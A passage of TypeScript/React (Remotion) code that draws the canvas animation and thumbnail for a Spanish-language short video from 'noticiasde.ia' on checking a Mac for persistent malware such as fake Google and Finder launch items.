    const hiList: { row: number; col: string; a: number }[] = [];
    if (g === 1) {
      if (t < T.si) hiList.push({ row: 1, col: GRN, a: fadeIn(t, T.normal) });
      else hiList.push({ row: 1, col: RED, a: fadeIn(t, T.si + 0.1) }, { row: 2, col: RED, a: fadeIn(t, T.si + 0.2) });
    }
    if (g === 2) hiList.push({ row: 2, col: GRN, a: fadeIn(t, T.ninguno - 0.3) }, { row: 3, col: GRN, a: fadeIn(t, T.ninguno - 0.25) });
    if (g === 3) {
      hiList.push({ row: ROW_KEYSTONE, col: RED, a: fadeIn(t, T.este) * fadeOut(t, T.otro, 0.3) + fadeIn(t, T.aunque) });
      hiList.push({ row: ROW_FINDER, col: RED, a: fadeIn(t, T.otro) });
    }
    const term = terminal(ctx, t, TX, y, (0.94 + 0.06 * inA) * push, inA * out, hiList);

    // etiqueta del grupo
    const tag = g === 1 ? "1 · TAREAS PROGRAMADAS" : g === 2 ? "2 · PERFILES" : "3 · LO QUE ARRANCA SOLO";
    chip(ctx, tag, W / 2, y - 60, pop(t, gStart) * out, ACC, "#111", 32);

    if (g === 1) {
      if (t < T.si) stamp(ctx, "✓ NORMAL", W / 2, 1230, t, T.normal + 0.5, GRN, -0.05, 56);
      else {
        stamp(ctx, "CADA 5 MIN", W / 2 - 200, 1260, t, T.descarga, RED, -0.06, 50);
        stamp(ctx, "DESCARGA Y EJECUTA", W / 2 + 120, 1380, t, T.descarga + 0.35, RED, 0.04, 44);
      }
    }
    if (g === 2) {
      stamp(ctx, "✓ NINGUNO", W / 2, 1280, t, T.ninguno, GRN, -0.05, 56);
      txt(ctx, "En el Mac del trabajo, el perfil de tu empresa es normal", W / 2, 1410, { size: 30, weight: 600, color: "#cfd6e4", a: fadeIn(t, T.ninguno + 0.3) });
    }
    if (g === 3) {
      // escondite favorito
      if (t >= T.escondite - 0.1 && t < T.este + 0.2) {
        const a = fadeIn(t, T.escondite - 0.1) * fadeOut(t, T.este - 0.1, 0.25);
        stamp(ctx, "ESCONDITE Nº1", W / 2, 1420, t, T.escondite, RED, -0.05, 62);
        txt(ctx, "del malware en Mac · SentinelOne, MITRE ATT&CK", W / 2, 1530, { size: 28, weight: 600, color: "#cfd6e4", a });
      }
      // keystone falso
      if (t >= T.este && t < T.otro + 0.1) {
        const a = fadeIn(t, T.este) * fadeOut(t, T.otro - 0.05, 0.2);
        const ry = term.rowY(ROW_KEYSTONE);
        void ry;
        chip(ctx, "MISMO NOMBRE QUE EL DE GOOGLE", W / 2, 1380, pop(t, T.este + 0.1) * a, RED, "#fff", 32);
        txt(ctx, "Malware real · AppleInsider, mayo 2026", W / 2, 1475, { size: 30, weight: 700, color: "#ffd0d5", a });
      }
      // finder falso
      if (t >= T.otro && t < T.ves + 0.1) {
        const a = fadeIn(t, T.otro) * fadeOut(t, T.ves - 0.05, 0.2);
        const ry = term.rowY(ROW_FINDER);
        void ry;
        chip(ctx, "LO DE APPLE EMPIEZA POR com.apple", W / 2, 1380, pop(t, T.otro + 0.1) * a, RED, "#fff", 30);
        txt(ctx, "Puerta trasera de Atomic Stealer · Moonlock", W / 2, 1475, { size: 30, weight: 700, color: "#ffd0d5", a });
      }
      // lupa sobre la lista
      if (t >= T.ves - 0.1) {
        const p = easeInOut((t - T.ves) / 1.6);
        const ly = lerp(term.rowY(4), term.rowY(12), p);
        const lx = 880;
        const a = fadeIn(t, T.ves - 0.1) * out;
        ctx.save();
        ctx.globalAlpha *= a;
        ctx.strokeStyle = "#ffffff";
        ctx.lineWidth = 12;
        ctx.beginPath();
        ctx.arc(lx, ly, 62, 0, Math.PI * 2);
        ctx.stroke();
        ctx.lineCap = "round";
        ctx.lineWidth = 20;
        ctx.beginPath();
        ctx.moveTo(lx + 46, ly + 46);
        ctx.lineTo(lx + 110, ly + 110);
        ctx.stroke();
        ctx.restore();
        if (out > 0.5) stamp(ctx, "AUNQUE PONGA GOOGLE", W / 2, 1480, t, T.aunque, YEL, -0.04, 48);
      }
    }
  }

  // ===== 4) pégaselo a Claude =====
  if (t >= T.no - 0.1 && t < T.si2 + 0.3) {
    const out = fadeOut(t, T.si2 - 0.05, 0.3);
    stamp(ctx, "NO LO BORRES", W / 2, 560, t, T.no + 0.12, RED, -0.05, 60);
    const s = easeOut((t - (T.pegaselo - 0.25)) / 0.45);
    chatCard(ctx, t, W / 2, 700, (0.9 + 0.1 * s) * out * (s > 0 ? 1 : 0));
  }

  // ===== 5) mándaselo a un amigo con Mac =====
  if (t >= T.si2 - 0.1 && t < T.sigueme + 0.3) {
    const out = fadeOut(t, T.sigueme - 0.1, 0.3);
    const a = fadeIn(t, T.si2 - 0.1) * out;
    ctx.save();
    ctx.globalAlpha *= a;
    laptop(ctx, W / 2 + 230, 1180, 0.9, fadeIn(t, T.mandaselo + 0.4));
    const p = easeInOut((t - T.mandaselo + 0.2) / 0.9);
    const px = lerp(200, W / 2 + 230, p);
    const py = lerp(1120, 1020, p) - Math.sin(p * Math.PI) * 220;
    paperPlane(ctx, px, py, 1.1, -0.3 + p * 0.5);
    ctx.restore();
    chip(ctx, "MÁNDASELO", W / 2 - 200, 620, pop(t, T.mandaselo) * out, ACC, "#111", 44);
    txt(ctx, "a tu amigo con Mac", W / 2 - 200, 705, { size: 36, weight: 700, a: fadeIn(t, T.mandaselo + 0.2) * out });
  }

  // ===== 6) cierre: noticiasde.ia sobre Gotham =====
  if (t >= T.sigueme - 0.1) {
    const s = pop(t, T.sigueme - 0.05, 0.4);
    ctx.save();
    ctx.translate(W / 2, 720);
    ctx.scale(s, s);
    txt(ctx, "noticiasde.ia", 0, 0, { size: 104, weight: 900, color: "#ffffff" });
    ctx.restore();
    ctx.fillStyle = ACC;
    const lw = 520 * easeOut((t - T.sigueme - 0.2) / 0.5);
    ctx.fillRect(W / 2 - lw / 2, 800, lw, 8);
    txt(ctx, "información útil, sin rodeos", W / 2, 870, { size: 38, weight: 600, color: "#e7e2d4", a: fadeIn(t, T.sigueme + 0.5, 0.4) });
  }

  captions(ctx, t);
  // marca
  txt(ctx, "noticiasde.ia", 70, 200, { size: 30, weight: 800, color: "rgba(255,255,255,0.75)", align: "left" });

  // viñeta + grano
  const vg = ctx.createRadialGradient(W / 2, H / 2, H * 0.3, W / 2, H / 2, H * 0.75);
  vg.addColorStop(0, "rgba(0,0,0,0)");
  vg.addColorStop(1, "rgba(0,0,0,0.6)");
  ctx.fillStyle = vg;
  ctx.fillRect(0, 0, W, H);
  // fundido de salida ~1 s después de la última palabra
  const k = clamp((LAST + 1.05 - t) / 0.45);
  if (k < 1) {
    ctx.fillStyle = `rgba(0,0,0,${1 - k})`;
    ctx.fillRect(0, 0, W, H);
  }
};

export const IntrusoReel: React.FC<{ withAudio?: boolean }> = ({ withAudio = true }) => {
  const frame = useCurrentFrame();
  const { fps } = useVideoConfig();
  const ref = useRef<HTMLCanvasElement>(null);
  const [handle] = useState(() => delayRender("fuentes"));
  const [ready, setReady] = useState(false);
  useLayoutEffect(() => {
    Promise.all([
      ...["600", "800", "900"].map((w) => document.fonts.load(`${w} 60px Inter`)),
      ...["500", "700", "800"].map((w) => document.fonts.load(`${w} 60px "JetBrains Mono"`)),
    ])
      .then(() => document.fonts.ready)
      .then(() => {
        setReady(true);
        continueRender(handle);
      });
  }, [handle]);
  useLayoutEffect(() => {
    if (!ready || !ref.current) return;
    const ctx = ref.current.getContext("2d")!;
    ctx.setTransform(1, 0, 0, 1, 0, 0);
    draw(ctx, frame / fps, frame);
  }, [frame, fps, ready]);
  return (
    <AbsoluteFill style={{ backgroundColor: "#05060f" }}>
      <canvas ref={ref} width={W} height={H} style={{ width: "100%", height: "100%" }} />
      {withAudio ? <Audio src={staticFile("mix/intruso-mac.wav")} /> : null}
    </AbsoluteFill>
  );
};

// ---------- portada ----------
export const IntrusoThumb: React.FC = () => {
  const ref = useRef<HTMLCanvasElement>(null);
  const [handle] = useState(() => delayRender("fuentes-portada"));
  useLayoutEffect(() => {
    Promise.all([
      ...["600", "800", "900"].map((w) => document.fonts.load(`${w} 60px Inter`)),
      ...["500", "700", "800"].map((w) => document.fonts.load(`${w} 60px "JetBrains Mono"`)),
    ])
      .then(() => document.fonts.ready)
      .then(() => {
        const ctx = ref.current!.getContext("2d")!;
        const t = T.otro + 0.9; // la lista con Google y Finder marcados
        drawCity(ctx, 6, 1.05, 0.6);
        ctx.fillStyle = "rgba(4,5,12,0.35)";
        ctx.fillRect(0, 0, W, H);
        terminal(ctx, t, TX, 760, 1, 1, [
          { row: ROW_KEYSTONE, col: RED, a: 1 },
          { row: ROW_FINDER, col: RED, a: 1 },
        ]);
        // título
        ctx.save();
        ctx.translate(W / 2, 300);
        ctx.rotate(-0.03);
        ctx.fillStyle = "#7b2cff";
        rr(ctx, -470, -120, 940, 240, 26);
        ctx.fill();
        txt(ctx, "¿ALGUIEN ESTÁ", 0, -45, { size: 96, weight: 900, color: "#ffffff" });
        txt(ctx, "EN TU MAC?", 0, 60, { size: 96, weight: 900, color: ACC });
        ctx.restore();
        ctx.save();
        ctx.translate(W / 2, 560);
        ctx.rotate(0.02);
        ctx.fillStyle = ACC;
        rr(ctx, -400, -56, 800, 112, 20);
        ctx.fill();
        txt(ctx, "3 COMANDOS PARA SABERLO", 0, 3, { size: 50, weight: 900, color: "#111", shadow: false });
        ctx.restore();
        stamp(ctx, "¿VIRUS?", 820, 1500, 10, 0, RED, -0.08, 70);
        continueRender(handle);
      });
  }, [handle]);
  return (
    <AbsoluteFill>
      <canvas ref={ref} width={W} height={H} style={{ width: "100%", height: "100%" }} />
    </AbsoluteFill>
  );
};
